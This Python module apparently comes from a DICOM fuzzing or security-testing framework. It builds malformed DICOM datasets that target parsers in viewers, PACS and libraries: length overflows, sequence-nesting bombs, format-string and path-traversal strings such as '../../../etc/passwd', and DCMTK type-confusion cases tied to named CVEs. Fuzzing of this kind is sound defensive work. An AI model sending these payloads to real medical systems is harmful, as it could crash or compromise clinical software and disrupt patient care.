# SPDX-License-Identifier: GPL-2.0-only
from ._common import *

# =============================================================================
# Parser Attacks - Target DICOM file/dataset parsers
# =============================================================================

class ParserAttacks:
    """
    Attacks targeting DICOM parsers (viewers, PACS, libraries).

    These generate malformed DICOM files/datasets that may crash or
    confuse parsers.
    """

    @staticmethod
    def invalid_vr(vr: str = 'XX') -> AttackResult:
        """Element with invalid VR code."""
        ds = Dataset() / Element.raw(
            tag=0x00100010,
            vr=vr,
            value=b'Test^Patient'
        )
        return AttackResult(
            name='invalid_vr',
            category='parser',
            payload=ds.encode(),
            description=f'PatientName with invalid VR "{vr}"',
            expected_behavior='Parser should reject or handle gracefully',
            metadata={'vr': vr}
        )

    @staticmethod
    def length_overflow(declared: int = 0xFFFFFFFE, actual: int = 10) -> AttackResult:
        """Length field larger than actual data.

        Uses 32-bit string VR UT when ``declared > 0xFFFF`` so Explicit VR
        parsers read the 4-byte length field rather than reading the 2 reserved
        bytes after a 16-bit VR (like PN) as a zero length.
        """
        vr = 'UT' if declared > 0xFFFF else 'PN'
        tag = 0x00104000 if vr == 'UT' else 0x00100010
        ds = Dataset() / Element.raw(
            tag=tag,
            vr=vr,
            length=declared,
            value=b'X' * actual
        )
        return AttackResult(
            name='length_overflow',
            category='parser',
            payload=ds.encode(),
            description=f'Declared length {declared:#x}, actual {actual}',
            expected_behavior='Parser should detect length mismatch',
            metadata={'declared': declared, 'actual': actual,
                      'bug_class': 'length-overflow'}
        )

    @staticmethod
    def length_underflow(declared: int = 1, actual: int = 1000) -> AttackResult:
        """Length field smaller than actual data."""
        ds = Dataset() / Element.raw(
            tag=0x00100010,
            vr='PN',
            length=declared,
            value=b'X' * actual
        )
        return AttackResult(
            name='length_underflow',
            category='parser',
            payload=ds.encode(),
            description=f'Declared length {declared}, actual {actual}',
            expected_behavior='Parser may read beyond declared boundary',
            metadata={'declared': declared, 'actual': actual,
                      'bug_class': 'length-mismatch'}
        )

    @staticmethod
    def undefined_length_abuse() -> AttackResult:
        """Undefined length without proper delimitation.

        Uses 32-bit VR OB on (7FE0,0010) Pixel Data so Explicit VR parsers read
        the 4-byte 0xFFFFFFFF undefined length (a 16-bit VR like LO has no
        reserved field, so ``LO\\x00\\x00`` would be read as length 0).
        """
        data = struct.pack('<HH', 0x7FE0, 0x0010)  # Pixel Data tag
        data += b'OB'  # 32-bit VR supporting undefined length
        data += b'\x00\x00'  # Reserved
        data += struct.pack('<I', 0xFFFFFFFF)  # Undefined length
        data += b'AAAA' * 100  # Data without item/sequence delimiter

        return AttackResult(
            name='undefined_length_abuse',
            category='parser',
            payload=data,
            description='Undefined length without sequence delimiter',
            expected_behavior='Parser should timeout or reject',
            metadata={
                'coverage_scope': 'undefined-length-handling',
                'bug_class': 'unterminated-undefined-length',
                'target_field': '(7FE0,0010) Pixel Data',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def sequence_bomb(depth: int = 500) -> AttackResult:
        """Deeply nested sequences (stack overflow attempt)."""
        data = b''
        for _ in range(depth):
            data += struct.pack('<HH', 0x0040, 0xA730)  # Content Sequence
            data += b'SQ'
            data += b'\x00\x00'
            data += struct.pack('<I', 0xFFFFFFFF)  # Undefined length
            data += struct.pack('<HH', 0xFFFE, 0xE000)  # Item tag
            data += struct.pack('<I', 0xFFFFFFFF)  # Undefined length

        for _ in range(depth):
            data += struct.pack('<HH', 0xFFFE, 0xE00D)  # Item delim
            data += struct.pack('<I', 0)
            data += struct.pack('<HH', 0xFFFE, 0xE0DD)  # Sequence delim
            data += struct.pack('<I', 0)

        return AttackResult(
            name='sequence_bomb',
            category='parser',
            payload=data,
            description=f'Sequence nested {depth} levels deep',
            expected_behavior='Parser may stack overflow or hang',
            metadata={'depth': depth, 'bug_class': 'recursion-stack-exhaustion',
                      'cve_related': 'CVE-2024-28877'}
        )

    @staticmethod
    def tag_out_of_order() -> AttackResult:
        """Tags not in ascending order."""
        ds = Dataset()
        ds._force_append(Element(0x0020, 0x000D, 'UI', '1.2.3'))  # Study UID
        ds._force_append(Element(0x0010, 0x0010, 'PN', 'Doe^John'))  # Patient Name

        return AttackResult(
            name='tag_out_of_order',
            category='parser',
            payload=ds.encode(),
            description='Tags in descending order',
            expected_behavior='Parser should reject or sort',
            metadata={
                'preserve_element_order': True,
                'coverage_scope': 'element-ordering',
                'bug_class': 'descending-tag-order',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def duplicate_tag() -> AttackResult:
        """Same tag appears twice (duplicate-tag handling; lineage:
        CVE-2024-24793, whose targeted reproduction lives in CVEAttacks)."""
        ds = Dataset()
        ds._force_append(Element(0x0010, 0x0010, 'PN', 'Doe^John'))
        ds._force_append(Element(0x0010, 0x0010, 'PN', 'Evil^Patient'))

        return AttackResult(
            name='duplicate_tag',
            category='parser',
            payload=ds.encode(),
            description='PatientName appears twice',
            expected_behavior='Parser behavior undefined - may use either',
            metadata={'bug_class': 'duplicate-tag', 'cve_related': 'CVE-2024-24793'}
        )

    @staticmethod
    def null_in_string() -> AttackResult:
        """Null bytes embedded in string value."""
        ds = Dataset() / Element(0x0010, 0x0010, 'PN', 'Doe\x00^John\x00\x00')

        return AttackResult(
            name='null_in_string',
            category='parser',
            payload=ds.encode(),
            description='Null bytes in PatientName',
            expected_behavior='Parser may truncate or include nulls',
            metadata={
                'coverage_scope': 'string-value-sanitization',
                'bug_class': 'embedded-null-truncation',
                'target_field': '(0010,0010) Patient Name',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def format_string_injection() -> AttackResult:
        """Format string patterns in string VR."""
        ds = Dataset()
        ds = ds / Element(0x0008, 0x1030, 'LO', '%s%s%s%s%s%s%s%s%n')  # Study Description
        ds = ds / Element(0x0010, 0x0010, 'PN', '%x%x%x%x%x%x%x%x')  # Patient Name

        return AttackResult(
            name='format_string_injection',
            category='parser',
            payload=ds.encode(),
            description='Format string patterns in string tags',
            expected_behavior='Parser should not interpret as format strings',
            metadata={'bug_class': 'format-string'}
        )

    @staticmethod
    def path_traversal_in_string() -> AttackResult:
        """Path traversal patterns in string VR."""
        ds = Dataset()
        ds = ds / Element(0x0008, 0x1010, 'SH', '../../../etc/passwd')  # Station Name
        ds = ds / Element(0x0010, 0x0010, 'PN', '..\\..\\..\\Windows\\System32')

        return AttackResult(
            name='path_traversal_in_string',
            category='parser',
            payload=ds.encode(),
            description='Path traversal sequences in string tags',
            expected_behavior='Parser should sanitize paths',
            metadata={'bug_class': 'path-traversal', 'cve_related': 'CVE-2022-2119'}
        )

    @staticmethod
    def unicode_expansion() -> AttackResult:
        """Non-ASCII text for character conversion testing."""
        dataset = Dataset()
        dataset.add(0x0008, 0x0005, 'CS', 'ISO_IR 192')
        dataset.add(0x0010, 0x0010, 'PN', b'\xc4\x80' * 1000)
        return AttackResult(
            name='unicode_expansion',
            category='parser',
            payload=dataset.encode(),
            description='Unicode that may expand during conversion',
            expected_behavior='Parser should handle encoding safely',
            metadata={'bug_class': 'charset-expansion'}
        )

    @staticmethod
    def generate_corpus(output_dir: str, count: int = 100) -> List[AttackResult]:
        """Generate fuzzing corpus of malformed DICOM files.

        Writes one malformed ``.dcm`` file per entry in a fixed 12-attack
        catalog and returns one ``AttackResult`` per file written. ``count``
        is therefore an upper bound: the returned list never exceeds the 12
        cataloged attacks, no matter how large ``count`` is.
        """
        os.makedirs(output_dir, exist_ok=True)
        results = []

        attacks = [
            ('invalid_vr_XX', lambda: ParserAttacks.invalid_vr('XX')),
            ('invalid_vr_00', lambda: ParserAttacks.invalid_vr('\x00\x00')),
            ('length_overflow', lambda: ParserAttacks.length_overflow()),
            ('length_underflow', lambda: ParserAttacks.length_underflow()),
            ('undefined_length', ParserAttacks.undefined_length_abuse),
            ('sequence_bomb_10', lambda: ParserAttacks.sequence_bomb(10)),
            ('sequence_bomb_100', lambda: ParserAttacks.sequence_bomb(100)),
            ('tag_out_of_order', ParserAttacks.tag_out_of_order),
            ('duplicate_tag', ParserAttacks.duplicate_tag),
            ('null_in_string', ParserAttacks.null_in_string),
            ('format_string', ParserAttacks.format_string_injection),
            ('path_traversal', ParserAttacks.path_traversal_in_string),
        ]

        for name, attack_fn in attacks:
            if len(results) >= count:
                break
            result = attack_fn()
            filepath = os.path.join(output_dir, f'{name}.dcm')

            file_data = part10_file(standard_file_meta(), dataset=result.payload)

            with open(filepath, 'wb') as f:
                f.write(file_data)

            result.metadata['filepath'] = filepath
            results.append(result)

        return results

    # -------------------------------------------------------------------------
    # Encoding-level confusion: the dataset disagrees with its declared syntax
    # -------------------------------------------------------------------------

    @staticmethod
    def sequence_depth_bomb(depth: int = 512) -> AttackResult:
        """Sequences nested ``depth`` levels deep, all undefined-length.

        Distinct from ``sequence_bomb``, which is wide rather than deep: a
        recursive-descent parser recurses once per level here, so the cost is
        stack rather than heap. Undefined lengths mean the depth is not
        knowable until the parser has already descended.
        """
        item_tag = struct.pack('<HHI', 0xFFFE, 0xE000, 0xFFFFFFFF)
        item_end = struct.pack('<HHI', 0xFFFE, 0xE00D, 0)
        sq_open = struct.pack('<HH2sHI', 0x0040, 0xA730, b'SQ', 0, 0xFFFFFFFF)
        sq_end = struct.pack('<HHI', 0xFFFE, 0xE0DD, 0)

        payload = b''
        for _ in range(depth):
            payload = sq_open + item_tag + payload + item_end + sq_end
        return AttackResult(
            name='sequence_depth_bomb',
            category='parser',
            payload=payload,
            description=f'Content Sequence nested {depth} levels deep, every '
                        'level undefined-length',
            expected_behavior='Parser should enforce a maximum nesting depth '
                              'rather than recurse per level',
            metadata={
                'depth': depth,
                'target_field': '(0040,A730) Content Sequence',
                'bug_class': 'unbounded-recursion',
                'coverage_scope': 'sequence-nesting-depth',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def explicit_vr_in_implicit_dataset() -> AttackResult:
        """Explicit-VR elements inside a dataset declared Implicit VR.

        Under Implicit VR the two bytes after the tag are the low half of a
        32-bit length, so a VR of 'SH' reads as length 0x00004853 - about 18 KB
        claimed from an element that carries 8.
        """
        payload = b''
        payload += struct.pack('<HHI', 0x0008, 0x0016, 26) + \
            SECONDARY_CAPTURE_SOP_CLASS_UID.encode('ascii')
        payload += struct.pack('<HH2sH', 0x0010, 0x0010, b'SH', 8) + b'Doe^John'
        payload += struct.pack('<HHI', 0x0010, 0x0020, 6) + b'ID0001'
        return AttackResult(
            name='explicit_vr_in_implicit_dataset',
            category='parser',
            payload=payload,
            description='Implicit VR dataset containing one explicitly-typed '
                        "element, whose VR bytes read as a ~18KB length",
            expected_behavior='Parser must bound each element length by the '
                              'remaining dataset rather than trusting it',
            metadata={
                'target_field': '(0010,0010) Patient Name',
                'bug_class': 'transfer-syntax-confusion',
                'coverage_scope': 'vr-encoding-confusion',
                'transfer_syntax': IMPLICIT_VR_LITTLE_ENDIAN_UID,
                'encoded_transfer_syntax': IMPLICIT_VR_LITTLE_ENDIAN_UID,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def byte_swapped_lengths() -> AttackResult:
        """Big-endian element headers inside a little-endian dataset.

        A length of 8 written big-endian reads as 0x0800 (2048) little-endian,
        so every element overruns; this reaches the same code as a genuine
        endianness misdetection without needing the peer to negotiate
        Explicit VR Big Endian.
        """
        payload = b''
        payload += struct.pack('>HH2sH', 0x0800, 0x0500, b'UI', 26) + \
            SECONDARY_CAPTURE_SOP_CLASS_UID.encode('ascii')
        payload += struct.pack('>HH2sH', 0x1000, 0x1000, b'PN', 8) + b'Doe^John'
        return AttackResult(
            name='byte_swapped_lengths',
            category='parser',
            payload=payload,
            description='Element headers encoded big-endian inside a dataset '
                        'declared little-endian',
            expected_behavior='Parser should fail on the resulting overruns '
                              'rather than read past the buffer',
            metadata={
                'bug_class': 'endianness-confusion',
                'coverage_scope': 'byte-order-confusion',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def group_length_mismatch() -> AttackResult:
        """A group length element that disagrees with the group it counts.

        Group length elements are retired but still parsed. Code that trusts
        one to size a group buffer, then copies the elements that actually
        follow, has a mismatch to exploit in either direction.
        """
        group_body = struct.pack('<HH2sH', 0x0010, 0x0010, b'PN', 8) + b'Doe^John'
        group_body += struct.pack('<HH2sH', 0x0010, 0x0020, b'LO', 6) + b'ID0001'
        payload = struct.pack('<HH2sHI', 0x0010, 0x0000, b'UL', 4, 0xFFFFFF00)
        payload += group_body
        return AttackResult(
            name='group_length_mismatch',
            category='parser',
            payload=payload,
            description=f'(0010,0000) Group Length claims 0xFFFFFF00 bytes; the '
                        f'group holds {len(group_body)}',
            expected_behavior='Parser should ignore or re-derive group length, '
                              'never size an allocation or copy from it',
            metadata={
                'target_field': '(0010,0000) Group Length',
                'declared_length': 0xFFFFFF00,
                'actual_length': len(group_body),
                'bug_class': 'length-vs-content-mismatch',
                'coverage_scope': 'group-length-handling',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def odd_length_values() -> AttackResult:
        """Odd-length values, which PS3.5 7.1.1 forbids.

        Every DICOM value is even-length; readers that assume it and step in
        two-byte units lose tag alignment for the rest of the dataset, so each
        subsequent element is read from the middle of the previous one.
        """
        payload = b''
        payload += struct.pack('<HH2sH', 0x0010, 0x0010, b'PN', 7) + b'Doe^Joh'
        payload += struct.pack('<HH2sH', 0x0010, 0x0020, b'LO', 5) + b'ID001'
        payload += struct.pack('<HH2sH', 0x0008, 0x0060, b'CS', 3) + b'CTX'
        return AttackResult(
            name='odd_length_values',
            category='parser',
            payload=payload,
            description='Three consecutive elements with odd value lengths '
                        '(PS3.5 7.1.1 requires even padding)',
            expected_behavior='Parser should reject odd lengths or realign '
                              'without misreading the following elements',
            metadata={
                'bug_class': 'alignment-desync',
                'coverage_scope': 'value-length-parity',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def sequence_delimiter_in_defined_length() -> AttackResult:
        """Sequence Delimitation Item inside a defined-length sequence.

        PS3.5 7.5 uses a delimiter only when the length is undefined. Here the
        sequence declares its length *and* carries a delimiter, so a parser
        that stops at whichever it sees first will disagree with one that
        honors the other about where the sequence ends.
        """
        item_body = struct.pack('<HH2sH', 0x0008, 0x0060, b'CS', 2) + b'OT'
        item = struct.pack('<HHI', 0xFFFE, 0xE000, len(item_body)) + item_body
        delimiter = struct.pack('<HHI', 0xFFFE, 0xE0DD, 0)
        trailing = struct.pack('<HH2sH', 0x0010, 0x0010, b'PN', 8) + b'Doe^John'
        sq_body = item + delimiter + trailing
        payload = struct.pack('<HH2sHI', 0x0040, 0xA730, b'SQ', 0, len(sq_body)) + sq_body
        return AttackResult(
            name='sequence_delimiter_in_defined_length',
            category='parser',
            payload=payload,
            description='Defined-length sequence also carries a Sequence '
                        'Delimitation Item, so its end is ambiguous',
            expected_behavior='Parser should honor the defined length '
                              'consistently and not resume outside the sequence',
            metadata={
                'target_field': '(0040,A730) Content Sequence',
                'bug_class': 'sequence-boundary-ambiguity',
                'coverage_scope': 'sequence-delimitation',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def private_creator_block_collision() -> AttackResult:
        """Two private creators claiming the same reserved block.

        PS3.5 7.8.1 gives each creator an exclusive block of 256 elements.
        Two creators reserving 0x0010 means the elements in that block belong
        to whichever the parser bound last, so a private element can be
        attributed to the wrong vendor's handler.
        """
        payload = b''
        payload += struct.pack('<HH2sH', 0x0009, 0x0010, b'LO', 8) + b'VENDOR_A'
        payload += struct.pack('<HH2sH', 0x0009, 0x0010, b'LO', 8) + b'VENDOR_B'
        payload += struct.pack('<HH2sHI', 0x0009, 0x1001, b'OB', 0, 4) + b'\xde\xad\xbe\xef'
        return AttackResult(
            name='private_creator_block_collision',
            category='parser',
            payload=payload,
            description='Two private creators reserve block 0x0010 of group '
                        '0x0009; one private element then follows',
            expected_behavior='Parser should reject the duplicate reservation '
                              'rather than silently rebind the block',
            metadata={
                'target_field': '(0009,0010) Private Creator',
                'bug_class': 'private-block-rebinding',
                'coverage_scope': 'private-creator-reservation',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def explicit_vr_dictionary_type_confusion() -> AttackResult:
        """Standard sequence/numeric tags encoded with wrong Explicit VRs.

        In DCMTK 3.6.6 (dcobject.cc:50), ``dcmPreferVRFromDataDictionary``
        defaults to ``OFFalse``: ``DcmItem::readTagAndLength`` trusts the
        2-byte VR sent on the wire and instantiates the corresponding
        ``DcmElement`` subclass (e.g. ``DcmLongString`` for ``LO``). Any
        downstream consumer that looks up a known tag via ``search()`` or
        ``findAndGetElement()`` and performs an unchecked C-style cast to
        ``DcmSequenceOfItems*`` or ``DcmUnsignedShort*`` triggers CWE-843
        type confusion.
        """
        payload = b''.join([
            Element(0x0008, 0x0016, 'UI', SECONDARY_CAPTURE_SOP_CLASS_UID).encode(),
            Element(0x0008, 0x0018, 'UI', DEFAULT_SOP_INSTANCE_UID).encode(),
            Element.raw(0x00081115, b'LO', b'NOT_A_SEQUENCE').encode(),
            Element.raw(0x00081140, b'LO', b'NOT_AN_IMAGE_SEQ').encode(),
            Element.raw(0x00280010, b'LO', b'NOT_UINT16').encode(),
            Element.raw(0x00280011, b'LO', b'NOT_UINT16').encode(),
            Element.raw(0x00283010, b'LO', b'NOT_VOI_LUT_SQ').encode(),
        ])
        return AttackResult(
            name='explicit_vr_dictionary_type_confusion',
            category='parser',
            payload=payload,
            description='Standard sequence/numeric tags ((0008,1115), '
                        '(0008,1140), (0028,0010), (0028,0011), (0028,3010)) '
                        'encoded with Explicit VR LO to probe unchecked '
                        'DcmElement subclass casts when '
                        'dcmPreferVRFromDataDictionary is OFFalse',
            expected_behavior='Parser and consumers must check element VR/ident() '
                              'before downcasting DcmElement pointers',
            metadata={
                'target_field': '(0008,1115)/(0028,0010)/(0028,3010)',
                'bug_class': 'type-confusion',
                'coverage_scope': 'explicit-vr-vs-dictionary-type',
                'cve_related': 'CVE-2024-28130',
                'transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'encoded_transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def functional_group_path_nonleaf_confusion() -> AttackResult:
        """SharedFunctionalGroupsSequence (5200,9229) paths with non-leaf / wrong-VR nodes.

        Targets ``DcmTreeNode::readValues`` (``DcmPathProcessor::findOrCreatePath``)
        when evaluating configured ``InstanceType3Paths`` such as
        ``SharedFunctionalGroupsSequence[0].CTAcquisitionDetailsSequence[0].GantryDetectorTilt``
        and ``SharedFunctionalGroupsSequence[0].PixelMeasuresSequence[0].SliceThickness``.
        Encoding leaf target ``(0018,1120) GantryDetectorTilt`` as an ``SQ``
        (``!obj->isLeaf()``) and intermediate sequence ``(0028,9110)`` as ``LO``
        exercises the non-leaf and path-mismatch branches in ``DcmTreeNode.cpp``.
        """
        empty_sq = struct.pack('<HH2sHI', 0x0018, 0x1120, b'SQ', 0, 0)
        ct_acq_item = struct.pack('<HHI', 0xFFFE, 0xE000, len(empty_sq)) + empty_sq
        ct_acq_sq = (struct.pack('<HH2sHI', 0x0018, 0x9321, b'SQ', 0, len(ct_acq_item))
                     + ct_acq_item)
        pix_meas_lo = Element.raw(0x00289110, b'LO', b'NOT_A_SEQUENCE').encode()
        voi_win_sq = struct.pack('<HH2sHI', 0x0028, 0x1050, b'SQ', 0, 0)
        voi_item = struct.pack('<HHI', 0xFFFE, 0xE000, len(voi_win_sq)) + voi_win_sq
        frame_voi_sq = (struct.pack('<HH2sHI', 0x0028, 0x9132, b'SQ', 0, len(voi_item))
                        + voi_item)
        shared_body = ct_acq_sq + pix_meas_lo + frame_voi_sq
        shared_item = struct.pack('<HHI', 0xFFFE, 0xE000, len(shared_body)) + shared_body
        shared_sq = (struct.pack('<HH2sHI', 0x5200, 0x9229, b'SQ', 0, len(shared_item))
                     + shared_item)
        payload = b''.join([
            Element(0x0008, 0x0016, 'UI', SECONDARY_CAPTURE_SOP_CLASS_UID).encode(),
            Element(0x0008, 0x0018, 'UI', DEFAULT_SOP_INSTANCE_UID).encode(),
            Element(0x0008, 0x0060, 'CS', 'CT').encode(),
            Element(0x0010, 0x0010, 'PN', 'Path^NonLeaf').encode(),
            Element(0x0010, 0x0020, 'LO', 'PATH001').encode(),
            Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.1').encode(),
            Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.2').encode(),
            shared_sq,
        ])
        return AttackResult(
            name='functional_group_path_nonleaf_confusion',
            category='parser',
            payload=payload,
            description='SharedFunctionalGroupsSequence (5200,9229) with '
                        'non-leaf SQ at (0018,1120)/(0028,1050) and scalar LO '
                        'at (0028,9110) PixelMeasuresSequence',
            expected_behavior='DcmPathProcessor/DcmTreeNode must null-check '
                              'and reject non-leaf or non-sequence path nodes',
            metadata={
                'target_field': '(5200,9229) SharedFunctionalGroupsSequence',
                'bug_class': 'non-leaf-sequence-path',
                'coverage_scope': 'dcmpathprocessor-functional-groups',
                'transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'encoded_transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def missing_or_wrong_vr_image_dimensions() -> AttackResult:
        """Image dataset where Rows/Columns/BitsAllocated use string VR LO.

        In DICOM volume readers using DCMTK,
        ``unsigned short rows, cols, samplesPerPixel, bitsAllocated;`` are
        uninitialized stack variables populated via ``ds->findAndGetUint16(...)``
        without checking the return ``OFCondition``. Encoding ``(0028,0010)`` and
        ``(0028,0011)`` with VR ``LO`` makes ``findAndGetUint16`` fail while
        ``tagExistsWithValue`` still returns ``OFTrue``.
        """
        payload = b''.join([
            Element(0x0008, 0x0016, 'UI', CT_IMAGE_STORAGE_SOP_CLASS_UID).encode(),
            Element(0x0008, 0x0018, 'UI', DEFAULT_SOP_INSTANCE_UID).encode(),
            Element(0x0008, 0x0060, 'CS', 'CT').encode(),
            Element(0x0010, 0x0010, 'PN', 'Uninit^Dims').encode(),
            Element(0x0010, 0x0020, 'LO', 'UNINIT01').encode(),
            Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.1').encode(),
            Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.2').encode(),
            Element(0x0028, 0x0002, 'US', 1).encode(),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2').encode(),
            Element.raw(0x00280010, b'LO', b'512 ').encode(),
            Element.raw(0x00280011, b'LO', b'512 ').encode(),
            Element(0x0028, 0x0100, 'US', 16).encode(),
            Element(0x0028, 0x0101, 'US', 16).encode(),
            Element(0x0028, 0x0102, 'US', 15).encode(),
            Element(0x0028, 0x0103, 'US', 0).encode(),
            Element.raw(0x7FE00010, b'OW', b'\x00' * 32).encode(),
        ])
        return AttackResult(
            name='missing_or_wrong_vr_image_dimensions',
            category='parser',
            payload=payload,
            description='Image dataset with (0028,0010) Rows and (0028,0011) '
                        'Columns encoded as VR LO so findAndGetUint16 leaves '
                        'stack dimensions uninitialized',
            expected_behavior='Volume builder must check findAndGetUint16 '
                              'return status and initialize stack dimensions',
            metadata={
                'target_field': '(0028,0010)/(0028,0011) Rows/Columns',
                'bug_class': 'uninitialized-stack-variable',
                'coverage_scope': 'unchecked-findandgetuint16-dimensions',
                'transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'encoded_transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'sop_class_uid': CT_IMAGE_STORAGE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def charset_iconv_fallback_and_escape_truncation() -> AttackResult:
        """Multi-valued ISO-2022 SpecificCharacterSet with invalid byte sequences.

        When ``dset->convertCharacterSet(charset, "ISO_IR 192", ...)`` fails in
        a DICOM scanner or C-FIND handler, ignoring the error can pass raw
        invalid byte sequences into UTF-8 conversion and database insertion.
        """
        bad_text = b'\x1b$B\xff\xfe\x80\xc0\xaf\x00Hidden^AfterNul'
        payload = b''.join([
            Element(0x0008, 0x0005, 'CS', 'ISO 2022 IR 13\\ISO 2022 IR 87').encode(),
            Element(0x0008, 0x0016, 'UI', SECONDARY_CAPTURE_SOP_CLASS_UID).encode(),
            Element(0x0008, 0x0018, 'UI', DEFAULT_SOP_INSTANCE_UID).encode(),
            Element(0x0008, 0x0060, 'CS', 'OT').encode(),
            Element.raw(0x00081030, b'LO', bad_text).encode(),
            Element.raw(0x0008103E, b'LO', bad_text).encode(),
            Element.raw(0x00100010, b'PN', bad_text).encode(),
            Element(0x0010, 0x0020, 'LO', 'CHARSET01').encode(),
            Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.1').encode(),
            Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.2').encode(),
        ])
        return AttackResult(
            name='charset_iconv_fallback_and_escape_truncation',
            category='parser',
            payload=payload,
            description='ISO 2022 IR 13\\ISO 2022 IR 87 SpecificCharacterSet '
                        'with ill-formed escape/UTF-8 bytes and embedded NUL',
            expected_behavior='Scanner/SCP must handle failed character-set '
                              'conversion without truncation or invalid UTF-8 DB writes',
            metadata={
                'target_field': '(0008,0005) SpecificCharacterSet',
                'bug_class': 'charset-fallback-confusion',
                'coverage_scope': 'iconv-to-boost-locale-fallback',
                'transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'encoded_transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every parser attack payload."""
        yield cls.invalid_vr()
        yield cls.length_overflow()
        yield cls.length_underflow()
        yield cls.undefined_length_abuse()
        yield cls.sequence_bomb()
        yield cls.tag_out_of_order()
        yield cls.duplicate_tag()
        yield cls.null_in_string()
        yield cls.format_string_injection()
        yield cls.path_traversal_in_string()
        yield cls.unicode_expansion()
        yield cls.sequence_depth_bomb()
        yield cls.explicit_vr_in_implicit_dataset()
        yield cls.byte_swapped_lengths()
        yield cls.group_length_mismatch()
        yield cls.odd_length_values()
        yield cls.sequence_delimiter_in_defined_length()
        yield cls.private_creator_block_collision()
        yield cls.explicit_vr_dictionary_type_confusion()
        yield cls.functional_group_path_nonleaf_confusion()
        yield cls.missing_or_wrong_vr_image_dimensions()
        yield cls.charset_iconv_fallback_and_escape_truncation()
